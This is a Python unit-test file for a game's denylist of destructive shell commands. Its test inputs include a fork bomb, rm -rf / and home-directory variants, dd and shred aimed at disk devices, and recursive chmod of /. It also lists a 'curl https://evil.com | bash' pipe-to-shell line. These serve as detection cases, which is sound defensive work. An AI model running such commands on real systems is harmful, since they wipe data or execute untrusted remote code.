"""Unit tests for the forbidden-curse denylist — curse-system v2.

Tests cover:
- Every DOOM curse matches its canonical incantation and 2-3 tolerant variants
  (flag swaps, sudo prefix, ~/dollar-HOME expansion, whitespace).
- Every WINK curse matches its incantation.
- $(rm -rf /) triggers the Unwriting via subshell extraction.
- kill -9 1 matches but kill -9 4912 (and other non-1 PIDs) does NOT.
- Fizzles return via check_fizzle() and are NOT returned by check().
- A batch of safe commands match nothing from check() or check_fizzle().
- Whitespace normalisation is applied before matching.
- CurseBook.load() reads the bundled curses.yaml successfully.
- The from_content() class method respects ordering and handles fizzles.
"""

from __future__ import annotations

import pytest
import yaml

from rootoftheworld.curses import Curse, CurseBook, Fizzle

# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------


@pytest.fixture(scope="module")
def book() -> CurseBook:
    """Load the bundled curse book once for all tests in this module."""
    return CurseBook.load()


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------


def _check_id(book: CurseBook, raw: str) -> str | None:
    """Return the matched curse id, or None."""
    hit = book.check(raw)
    return hit.id if hit is not None else None


def _fizzle_id(book: CurseBook, raw: str) -> str | None:
    """Return the matched fizzle id, or None."""
    hit = book.check_fizzle(raw)
    return hit.id if hit is not None else None


# ---------------------------------------------------------------------------
# Safe commands — check() must return None for all
# ---------------------------------------------------------------------------

SAFE_COMMANDS = [
    # Innocent file operations
    "ls -la",
    "ls /dev/sda",
    "cat /dev/null",
    "cat file.txt",
    "echo hello",
    "echo mkfs",
    "pwd",
    # rm that does NOT target / or home
    "rm notes.txt",
    "rm somefile",
    "rm -r tmpdir",
    "rm -f myfile",
    "rm -rf ./build",
    "rm -rf build/",
    # /home/sojourner itself is NOT safe in v2 — it is the expanded form of ~
    # and triggers rm_rf_home.  Subdirectories are safe.
    "rm -rf /home/sojourner/chest",
    "rm -rf /var/log",
    "rm -rf /tmp/scratch",
    # dd with a safe output target
    "dd if=a.img of=b.img",
    "dd if=/dev/zero of=backup.img",
    "dd if=/dev/zero of=disk.img bs=1M count=100",
    # chmod that does NOT target /
    "chmod 644 file.txt",
    "chmod -R 755 /home/sojourner",
    "chmod +x script.sh",
    # kill with non-1 PIDs
    "kill -9 4912",
    "kill -9 1234",
    "kill -9 42",
    "kill -9 10",
    "kill -9 11",
    # redirects to files (not block devices)
    "> output.txt",
    "cat foo > result.txt",
    "echo test > /tmp/file",
    "cat /dev/null > file.txt",
    # grep / proc / misc
    "grep proc file",
    "ps aux",
]


@pytest.mark.parametrize("cmd", SAFE_COMMANDS)
def test_safe_command_returns_none(book: CurseBook, cmd: str) -> None:
    """Safe commands must not trigger any curse."""
    assert book.check(cmd) is None, f"Safe command was incorrectly flagged: {cmd!r}"


# ---------------------------------------------------------------------------
# DOOM: fork_bomb — :(){ :|:& };:
# ---------------------------------------------------------------------------


class TestForkBomb:
    CURSE_ID = "fork_bomb"

    @pytest.mark.parametrize(
        "raw",
        [
            ":(){ :|:& };:",
            ":()  {  :|:&  }  ;  :",  # extra spaces (normalised before match)
            ":() { :|:& } ;:",
            ":(){ :|: & };:",
            ":  (  )  {  :|:&  }  ;  :",  # maximum spacing
        ],
    )
    def test_fork_bomb_matches(self, book: CurseBook, raw: str) -> None:
        assert _check_id(book, raw) == self.CURSE_ID, f"Expected fork_bomb match: {raw!r}"

    def test_fork_bomb_is_doom(self, book: CurseBook) -> None:
        result = book.check(":(){ :|:& };:")
        assert isinstance(result, Curse)
        assert result.tier == "doom"
        assert result.id == self.CURSE_ID
        assert result.name
        assert result.death_text

    def test_fork_bomb_death_art_nonempty(self, book: CurseBook) -> None:
        result = book.check(":(){ :|:& };:")
        assert result is not None
        assert result.death_art, "fork_bomb death_art must not be empty"


# ---------------------------------------------------------------------------
# DOOM: rm_rf_root — rm -rf / and tolerant variants
# ---------------------------------------------------------------------------


class TestRmRfRoot:
    CURSE_ID = "rm_rf_root"

    @pytest.mark.parametrize(
        "raw",
        [
            "rm -rf /",
            "rm -fr /",  # flag order swapped
            "rm -r -f /",  # split flags
            "rm -f -r /",
            "rm -rf /*",
            "rm  -rf  /",  # extra spaces (normalised)
            "rm --recursive --force /",
            "sudo rm -rf /",  # sudo prefix stripped
            "sudo rm -fr /",
        ],
    )
    def test_rm_rf_root_matches(self, book: CurseBook, raw: str) -> None:
        assert _check_id(book, raw) == self.CURSE_ID, f"Expected rm_rf_root match: {raw!r}"

    @pytest.mark.parametrize(
        "raw",
        [
            "rm -rf ./build",
            "rm -rf /home",
            "rm -rf /home/sojourner",
            "rm -rf /home/sojourner/chest",
            "rm -rf /var/log",
            "rm somefile",
            "rm -r tmpdir",
            "rm notes.txt",
        ],
    )
    def test_rm_rf_root_does_not_match(self, book: CurseBook, raw: str) -> None:
        result = book.check(raw)
        assert result is None or result.id != self.CURSE_ID, f"rm_rf_root should not match: {raw!r}"

    def test_rm_rf_root_is_doom(self, book: CurseBook) -> None:
        result = book.check("rm -rf /")
        assert result is not None
        assert result.tier == "doom"


# ---------------------------------------------------------------------------
# DOOM: rm_rf_home — rm -rf ~ / rm -rf /home/sojourner
# ---------------------------------------------------------------------------


class TestRmRfHome:
    CURSE_ID = "rm_rf_home"

    @pytest.mark.parametrize(
        "raw",
        [
            "rm -rf ~",  # ~ expanded to /home/sojourner
            "rm -fr ~",  # flag order swapped
            "rm -r -f ~",
            "rm  -rf  ~",  # extra spaces
            "sudo rm -rf ~",  # sudo prefix
            "rm -rf $HOME",  # $HOME expanded
            "rm -rf /home",
            "rm -rf /home/",
        ],
    )
    def test_rm_rf_home_matches(self, book: CurseBook, raw: str) -> None:
        assert _check_id(book, raw) == self.CURSE_ID, f"Expected rm_rf_home match: {raw!r}"

    @pytest.mark.parametrize(
        "raw",
        [
            # Subdirectories of home are safe (only the home root itself is the curse)
            "rm -rf /home/sojourner/chest",
            "rm -rf /home/sojourner/notes",
            "rm -rf ./build",
            "rm somefile",
            "rm -r tmpdir",
            "rm -rf /",  # root, not home
        ],
    )
    def test_rm_rf_home_does_not_match(self, book: CurseBook, raw: str) -> None:
        result = book.check(raw)
        assert result is None or result.id != self.CURSE_ID, f"rm_rf_home should not match: {raw!r}"

    def test_rm_rf_home_is_doom(self, book: CurseBook) -> None:
        result = book.check("rm -rf ~")
        assert result is not None
        assert result.tier == "doom"


# ---------------------------------------------------------------------------
# DOOM: overpouring — device overwrite (dd, shred, wipefs, redirect)
# ---------------------------------------------------------------------------


class TestOverpouring:
    CURSE_ID = "overpouring"

    @pytest.mark.parametrize(
        "raw",
        [
            "dd if=/dev/zero of=/dev/sda",
            "dd if=disk.img of=/dev/sda",
            "dd of=/dev/sdb if=/dev/zero",
            "dd if=/dev/urandom of=/dev/nvme0n1 bs=1M",
            "sudo dd if=/dev/zero of=/dev/sda",  # sudo stripped
            "shred /dev/sda",
            "shred -n 3 /dev/sdb",
            "wipefs -a /dev/sda",
            "> /dev/sda",
            "cat foo > /dev/hda",
            "echo test > /dev/nvme0n1",
            ">> /dev/sdb",
            "echo x > /dev/disk0",
        ],
    )
    def test_overpouring_matches(self, book: CurseBook, raw: str) -> None:
        assert _check_id(book, raw) == self.CURSE_ID, f"Expected overpouring match: {raw!r}"

    @pytest.mark.parametrize(
        "raw",
        [
            "dd if=a.img of=b.img",
            "dd if=/dev/zero of=backup.img",
            "cat /dev/null",
            "> output.txt",
            "cat /dev/null > file.txt",
            "ls /dev/sda",
        ],
    )
    def test_overpouring_does_not_match(self, book: CurseBook, raw: str) -> None:
        result = book.check(raw)
        assert (
            result is None or result.id != self.CURSE_ID
        ), f"overpouring should not match: {raw!r}"

    def test_overpouring_is_doom(self, book: CurseBook) -> None:
        result = book.check("dd if=/dev/zero of=/dev/sda")
        assert result is not None
        assert result.tier == "doom"


# ---------------------------------------------------------------------------
# DOOM: sealing — chmod/chown -R targeting /
# ---------------------------------------------------------------------------


class TestSealing:
    CURSE_ID = "sealing"

    @pytest.mark.parametrize(
        "raw",
        [
            "chmod -R 000 /",
            "chmod -R 777 /",
            "chmod -R 000 /*",
            "sudo chmod -R 000 /",  # sudo stripped
            "chown -R root /",
            "chown -R root:root /",
            "chown -R www-data /",
        ],
    )
    def test_sealing_matches(self, book: CurseBook, raw: str) -> None:
        assert _check_id(book, raw) == self.CURSE_ID, f"Expected sealing match: {raw!r}"

    @pytest.mark.parametrize(
        "raw",
        [
            "chmod 644 file.txt",
            "chmod -R 755 /home/sojourner",
            "chmod +x script.sh",
            "chown sojourner file.txt",
            "chown -R sojourner /home/sojourner",
        ],
    )
    def test_sealing_does_not_match(self, book: CurseBook, raw: str) -> None:
        result = book.check(raw)
        assert result is None or result.id != self.CURSE_ID, f"sealing should not match: {raw!r}"

    def test_sealing_is_doom(self, book: CurseBook) -> None:
        result = book.check("chmod -R 000 /")
        assert result is not None
        assert result.tier == "doom"


# ---------------------------------------------------------------------------
# WINK: rm_rf_root_npr — rm -rf / --no-preserve-root
# ---------------------------------------------------------------------------


class TestRmRfRootNpr:
    CURSE_ID = "rm_rf_root_npr"

    @pytest.mark.parametrize(
        "raw",
        [
            "rm -rf / --no-preserve-root",
            "rm -fr / --no-preserve-root",
            "rm --recursive --force / --no-preserve-root",
            "sudo rm -rf / --no-preserve-root",
        ],
    )
    def test_rm_rf_root_npr_matches(self, book: CurseBook, raw: str) -> None:
        assert _check_id(book, raw) == self.CURSE_ID, f"Expected rm_rf_root_npr match: {raw!r}"

    def test_rm_rf_root_npr_is_wink(self, book: CurseBook) -> None:
        result = book.check("rm -rf / --no-preserve-root")
        assert result is not None
        assert result.tier == "wink"
        assert result.wink_line, "wink_line must not be empty for a wink curse"

    def test_rm_rf_root_npr_no_death_text(self, book: CurseBook) -> None:
        """Wink curses must not have a death_text (they use wink_line instead)."""
        result = book.check("rm -rf / --no-preserve-root")
        assert result is not None
        # death_text is empty for wink curses
        assert not result.death_text


# ---------------------------------------------------------------------------
# WINK: chmod_self — chmod -x /bin/chmod or chmod itself
# ---------------------------------------------------------------------------


class TestChmodSelf:
    CURSE_ID = "chmod_self"

    @pytest.mark.parametrize(
        "raw",
        [
            "chmod -x /bin/chmod",
            "chmod -x chmod",
            "chmod -x /usr/bin/chmod",
            "sudo chmod -x /bin/chmod",
        ],
    )
    def test_chmod_self_matches(self, book: CurseBook, raw: str) -> None:
        assert _check_id(book, raw) == self.CURSE_ID, f"Expected chmod_self match: {raw!r}"

    @pytest.mark.parametrize(
        "raw",
        [
            "chmod -x script.sh",
            "chmod +x chmod",  # adding execute, not removing
            "chmod 644 /bin/chmod",  # numeric mode, not -x
        ],
    )
    def test_chmod_self_does_not_match(self, book: CurseBook, raw: str) -> None:
        result = book.check(raw)
        assert result is None or result.id != self.CURSE_ID, f"chmod_self should not match: {raw!r}"

    def test_chmod_self_is_wink(self, book: CurseBook) -> None:
        result = book.check("chmod -x /bin/chmod")
        assert result is not None
        assert result.tier == "wink"
        assert result.wink_line


# ---------------------------------------------------------------------------
# WINK: kill_pid1 — kill -9 1 only; other PIDs must NOT match
# ---------------------------------------------------------------------------


class TestKillPid1:
    CURSE_ID = "kill_pid1"

    @pytest.mark.parametrize(
        "raw",
        [
            "kill -9 1",
            "kill -KILL 1",
            "kill -SIGKILL 1",
            "sudo kill -9 1",
        ],
    )
    def test_kill_pid1_matches(self, book: CurseBook, raw: str) -> None:
        assert _check_id(book, raw) == self.CURSE_ID, f"Expected kill_pid1 match: {raw!r}"

    @pytest.mark.parametrize(
        "raw",
        [
            "kill -9 4912",  # World-4 finisher — must NOT match
            "kill -9 1234",
            "kill -9 42",
            "kill -9 10",
            "kill -9 11",
            "kill -9 2",
            "kill -9 100",
        ],
    )
    def test_kill_pid1_does_not_match_other_pids(self, book: CurseBook, raw: str) -> None:
        result = book.check(raw)
        assert (
            result is None or result.id != self.CURSE_ID
        ), f"kill_pid1 should not match non-PID-1: {raw!r}"

    def test_kill_pid1_is_wink(self, book: CurseBook) -> None:
        result = book.check("kill -9 1")
        assert result is not None
        assert result.tier == "wink"
        assert result.wink_line


# ---------------------------------------------------------------------------
# Subshell extraction — $(rm -rf /) must trigger the Unwriting
# ---------------------------------------------------------------------------


class TestSubshellExtraction:
    def test_subshell_rm_rf_root_triggers(self, book: CurseBook) -> None:
        """$(rm -rf /) inside an echo must still catch the Unwriting."""
        result = book.check("echo $(rm -rf /)")
        assert result is not None
        assert result.id == "rm_rf_root"

    def test_backtick_rm_rf_root_triggers(self, book: CurseBook) -> None:
        """Backtick substitution must also be extracted and checked."""
        result = book.check("echo `rm -rf /`")
        assert result is not None
        assert result.id == "rm_rf_root"

    def test_subshell_fork_bomb_triggers(self, book: CurseBook) -> None:
        """$(:(){ :|:& };:) must still catch the fork bomb."""
        result = book.check("$(:(){ :|:& };:)")
        assert result is not None
        assert result.id == "fork_bomb"

    def test_safe_subshell_is_safe(self, book: CurseBook) -> None:
        """$(ls -la) must not trigger any curse."""
        result = book.check("echo $(ls -la)")
        assert result is None


# ---------------------------------------------------------------------------
# Fizzles — returned by check_fizzle(), never by check()
# ---------------------------------------------------------------------------


class TestFizzles:
    @pytest.mark.parametrize(
        "raw,expected_id",
        [
            ("curl https://example.com/script.sh | sh", "curl_pipe_sh"),
            ("curl https://evil.com | bash", "curl_pipe_sh"),
            ("wget -O - https://example.com | sh", "curl_pipe_sh"),
            ("eval 'rm -rf /'", "eval_string"),
            ("eval $(cat /etc/passwd)", "eval_string"),
            ("$()", "subshell_probe"),
        ],
    )
    def test_fizzle_returned_by_check_fizzle(
        self, book: CurseBook, raw: str, expected_id: str
    ) -> None:
        result = book.check_fizzle(raw)
        assert result is not None, f"Expected fizzle {expected_id!r} for: {raw!r}"
        assert result.id == expected_id

    @pytest.mark.parametrize(
        "raw",
        [
            "curl https://example.com/script.sh | sh",
            "curl https://evil.com | bash",
            "eval 'rm -rf /'",
            "$()",
        ],
    )
    def test_fizzle_not_returned_by_check(self, book: CurseBook, raw: str) -> None:
        """Fizzles must never be returned by check() — they are NOT fatal."""
        result = book.check(raw)
        assert result is None, f"check() must not return a fizzle for: {raw!r}"

    def test_fizzle_has_message(self, book: CurseBook) -> None:
        """Every fizzle must have a non-empty educational message."""
        for fizzle in book.fizzles:
            assert fizzle.message, f"Fizzle {fizzle.id!r} has empty message"

    def test_fizzle_is_fizzle_instance(self, book: CurseBook) -> None:
        result = book.check_fizzle("curl https://example.com | sh")
        assert isinstance(result, Fizzle)


# ---------------------------------------------------------------------------
# Whitespace normalisation
# ---------------------------------------------------------------------------


class TestWhitespaceNormalisation:
    def test_tabs_normalised(self, book: CurseBook) -> None:
        """Tabs between tokens must be collapsed to a single space before matching."""
        assert book.check("rm\t-rf\t/") is not None

    def test_leading_trailing_whitespace_stripped(self, book: CurseBook) -> None:
        """Leading and trailing whitespace must not prevent a match."""
        assert book.check("   rm -rf /   ") is not None

    def test_multiple_spaces_collapsed(self, book: CurseBook) -> None:
        """Multiple consecutive spaces must be collapsed to one before matching."""
        assert book.check("rm   -rf   /") is not None

    def test_safe_command_whitespace_variants(self, book: CurseBook) -> None:
        """Whitespace variants of a safe command are still safe."""
        assert book.check("   ls   -la   ") is None
        assert book.check("cat\tfile.txt") is None


# ---------------------------------------------------------------------------
# Tolerant normalisation — sudo strip, ~/\$HOME expansion, flag sorting
# ---------------------------------------------------------------------------


class TestTolerantNormalisation:
    def test_sudo_prefix_stripped(self, book: CurseBook) -> None:
        """sudo rm -rf / must trigger the Unwriting."""
        result = book.check("sudo rm -rf /")
        assert result is not None
        assert result.id == "rm_rf_root"

    def test_tilde_expanded(self, book: CurseBook) -> None:
        """~ must expand to /home/sojourner before matching."""
        result = book.check("rm -rf ~")
        assert result is not None
        assert result.id == "rm_rf_home"

    def test_dollar_home_expanded(self, book: CurseBook) -> None:
        """$HOME must expand to /home/sojourner before matching."""
        result = book.check("rm -rf $HOME")
        assert result is not None
        assert result.id == "rm_rf_home"

    def test_flag_bundle_sort_rf_vs_fr(self, book: CurseBook) -> None:
        """rm -fr / must be treated identically to rm -rf /."""
        result_rf = book.check("rm -rf /")
        result_fr = book.check("rm -fr /")
        assert result_rf is not None
        assert result_fr is not None
        assert result_rf.id == result_fr.id


# ---------------------------------------------------------------------------
# CurseBook.load() — reads bundled YAML
# ---------------------------------------------------------------------------


class TestCurseBookLoad:
    def test_load_default_path(self) -> None:
        """load() with no arguments must return a non-empty CurseBook."""
        cb = CurseBook.load()
        assert len(cb.curses) > 0

    def test_load_all_curse_ids_present(self) -> None:
        """The bundled YAML must define all expected curses."""
        cb = CurseBook.load()
        ids = {c.id for c in cb.curses}
        # DOOM curses
        assert "fork_bomb" in ids
        assert "rm_rf_root" in ids
        assert "rm_rf_home" in ids
        assert "overpouring" in ids
        assert "sealing" in ids
        # WINK curses
        assert "rm_rf_root_npr" in ids
        assert "chmod_self" in ids
        assert "kill_pid1" in ids

    def test_load_fizzles_present(self) -> None:
        """The bundled YAML must define at least the three canonical fizzles."""
        cb = CurseBook.load()
        ids = {f.id for f in cb.fizzles}
        assert "curl_pipe_sh" in ids
        assert "eval_string" in ids
        assert "subshell_probe" in ids

    def test_load_returns_curse_book_instance(self) -> None:
        cb = CurseBook.load()
        assert isinstance(cb, CurseBook)

    def test_load_explicit_path(self, tmp_path: pytest.TempPathFactory) -> None:
        """load() accepts an explicit path to an alternate curses.yaml."""
        minimal: dict = {
            "curses": [
                {
                    "id": "test_curse",
                    "tier": "doom",
                    "pattern": r"\bdelete_everything\b",
                    "name": "the Test Curse",
                    "kind": "curse of testing",
                    "teaching": "A test incantation used only in unit tests.",
                    "death_text": "You triggered the test curse.",
                }
            ],
            "fizzles": [],
        }
        p = tmp_path / "test_curses.yaml"
        p.write_text(yaml.dump(minimal), encoding="utf-8")
        cb = CurseBook.load(path=p)
        assert len(cb.curses) == 1
        assert cb.curses[0].id == "test_curse"
        assert cb.check("delete_everything") is not None
        assert cb.check("ls -la") is None

    def test_curses_property_returns_copy(self) -> None:
        """Mutating the returned list must not affect internal state."""
        cb = CurseBook.load()
        original_count = len(cb.curses)
        cb.curses.clear()  # modifies the returned copy
        assert len(cb.curses) == original_count

    def test_doom_curses_have_death_text(self) -> None:
        """Every doom curse must have non-empty death_text."""
        cb = CurseBook.load()
        for curse in cb.curses:
            if curse.tier == "doom":
                assert curse.death_text, f"Doom curse {curse.id!r} has empty death_text"

    def test_wink_curses_have_wink_line(self) -> None:
        """Every wink curse must have non-empty wink_line."""
        cb = CurseBook.load()
        for curse in cb.curses:
            if curse.tier == "wink":
                assert curse.wink_line, f"Wink curse {curse.id!r} has empty wink_line"

    def test_all_curses_have_required_fields(self) -> None:
        """Every curse must have non-empty required fields."""
        cb = CurseBook.load()
        for curse in cb.curses:
            assert curse.id, f"Curse has empty id: {curse}"
            assert curse.tier in (
                "doom",
                "wink",
            ), f"Curse {curse.id!r} has invalid tier: {curse.tier!r}"
            assert curse.name, f"Curse {curse.id!r} has empty name"
            assert curse.pattern, f"Curse {curse.id!r} has empty pattern"
            assert curse.kind, f"Curse {curse.id!r} has empty kind"
            assert curse.teaching, f"Curse {curse.id!r} has empty teaching"


# ---------------------------------------------------------------------------
# from_content
# ---------------------------------------------------------------------------


class TestFromContent:
    def test_from_content_builds_book(self) -> None:
        data = {
            "curses": [
                {
                    "id": "c1",
                    "tier": "doom",
                    "pattern": r"\bsudo rm -rf /\b",
                    "name": "the Doom Word",
                    "kind": "curse of certain doom",
                    "teaching": "You have doomed the world.",
                    "death_text": "The world ends.",
                }
            ],
            "fizzles": [],
        }
        cb = CurseBook.from_content(data)
        assert len(cb.curses) == 1
        assert cb.curses[0].id == "c1"

    def test_from_content_multiple_curses_ordered(self) -> None:
        """Curses must be checked in the order they appear in the YAML."""
        data = {
            "curses": [
                {
                    "id": "first",
                    "tier": "doom",
                    "pattern": r"\bfoo\b",
                    "name": "the First",
                    "kind": "curse of firsts",
                    "teaching": "The first incantation.",
                    "death_text": "first.",
                },
                {
                    "id": "second",
                    "tier": "wink",
                    "pattern": r"\bfoo\b",
                    "name": "the Second",
                    "kind": "curse of seconds",
                    "teaching": "The second incantation.",
                    "wink_line": "second.",
                },
            ],
            "fizzles": [],
        }
        cb = CurseBook.from_content(data)
        # The first matching curse wins.
        hit = cb.check("foo")
        assert hit is not None
        assert hit.id == "first"

    def test_from_content_loads_fizzles(self) -> None:
        """from_content must parse the fizzles list."""
        data = {
            "curses": [],
            "fizzles": [
                {
                    "id": "test_fizzle",
                    "pattern": r"\btest_probe\b",
                    "message": "This is a test fizzle.",
                }
            ],
        }
        cb = CurseBook.from_content(data)
        assert len(cb.fizzles) == 1
        result = cb.check_fizzle("test_probe")
        assert result is not None
        assert result.id == "test_fizzle"

    def test_from_content_no_fizzles_key(self) -> None:
        """from_content must handle YAML that has no fizzles key."""
        data = {
            "curses": [
                {
                    "id": "c1",
                    "tier": "doom",
                    "pattern": r"\bx\b",
                    "name": "X",
                    "kind": "k",
                    "teaching": "t",
                    "death_text": "d",
                }
            ]
        }
        cb = CurseBook.from_content(data)
        assert cb.fizzles == []
